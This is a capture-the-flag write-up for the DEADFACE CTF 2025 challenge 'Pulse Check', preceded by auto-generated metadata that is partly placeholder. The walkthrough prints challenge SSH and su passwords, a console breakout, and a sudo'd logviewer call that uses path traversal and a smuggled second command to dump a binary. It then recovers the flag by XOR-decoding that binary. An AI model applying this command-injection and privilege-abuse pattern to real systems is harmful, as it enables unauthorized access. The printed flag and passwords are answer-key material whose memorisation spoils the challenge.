---
title: "Pulse Check - DEADFACE CTF 2025"
contest: "deadfaceCTF-2025-Writeups"
year: "2025"
difficulty: "medium"
vuln_type: "reverse_obfuscation"
tags:
  - "FORENSICS"
  - "LINUX"
attack_chain: "ssh gh0st404@hostbusters.deadface.io → cat ~/.dont_forget → From `~`, reuse the previous escalation path to access the `deephax` console:"
key_payload: "|"
one_liner: "Pulse Check - DEADFACE CTF 2025"
lesson: "|"
quality: "medium"
full_path: "deadfaceCTF-2025-Writeups-Pulse Check - DEADFACE CTF 2025.full.md"
meta_path: "deadfaceCTF-2025-Writeups-Pulse Check - DEADFACE CTF 2025.meta.md"
images_removed: true
images_removed_count: 1
schema_version: "v3.1.0-GitHub-Import"
summary: "Pulse Check - DEADFACE CTF 2025"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 6
images_count: 1
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/t4mpr/ctf-writeups/blob/main/deadfaceCTF-2025-Writeups/Hostbusters/pulse_check.md"
wp_author: "t4mpr"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（t4mpr-ctf-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: t4mpr-ctf-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Pulse Check - DEADFACE CTF 2025

# Pulse Check - DEADFACE CTF 2025
**Category:** `FORENSICS` `LINUX`
## Challenge Description

![Pulse Check](images/Pulse_Check.png)

> What is this machine doing? Our team has looked in various files and we can’t seem to locate the 7th flag. Maybe we need to characterize this host more. 
>>Submit the flag as deadface{flag_text}.
## Discovery
1. SSH into the host:
   ```bash
   ssh gh0st404@hostbusters.deadface.io
   # password: ReadySetG0!
   ```
2. From `~`, reuse the previous escalation path to access the `deephax` console:
   ```bash
   cat ~/.dont_forget
   su deephax          # password: Fr4gm3ntedSkull!!
   (deephax)> quit     # drop into Python shell
   ```

## Extract `dfcheckalive`
3. Use `logviewer` (running as mirveal) to copy and exfiltrate `/usr/bin/dfcheckalive`:
   ```python
   >>> os.system("sudo -u mirveal /usr/bin/logviewer '../../usr/bin/dfcheckalive; base64 /usr/bin/dfcheckalive; #'")
   ```
   - The command leverages directory traversal to access `/usr/bin/dfcheckalive` and appends a `base64` dump of the binary.
   - Redirect output locally (e.g., `> /tmp/df_hostbusters.txt`).

4. Convert the collected Base64 rows back into a binary:
   ```python
   import base64, re
   with open('/tmp/df_hostbusters.txt','r',errors='ignore') as f, open('/tmp/df_hostbusters.bin','wb') as out:
       for line in f:
           line = line.strip()
           if re.fullmatch(r'[A-Za-z0-9+/=]+', line):
               out.write(base64.b64decode(line))
   ```

## Recover Embedded Flag
5. Inspect `.rodata` to locate key/flag bytes (offsets vary but here key starts `0x2000`, ciphertext at `0x2020`):
   ```python
   from pathlib import Path
   data = Path('/tmp/df_hostbusters.bin').read_bytes()
   key = data[0x2000:0x2008]
   enc = data[0x2020:0x2020+0x27]
   flag = bytes(x ^ key[i % len(key)] for i, x in enumerate(enc))
   print(flag.decode())
   ```
   Output:
   ```
   deadface{hostbusters7_d8c0a4c4e64a5b78}
   ```

## Summary
An “alive” reporter binary contained an XOR-obfuscated flag. By copying the binary via the `logviewer` abuse, decoding it locally, and XORing the embedded encrypted blob against the repeating key material, the Hostbusters7 flag was recovered.
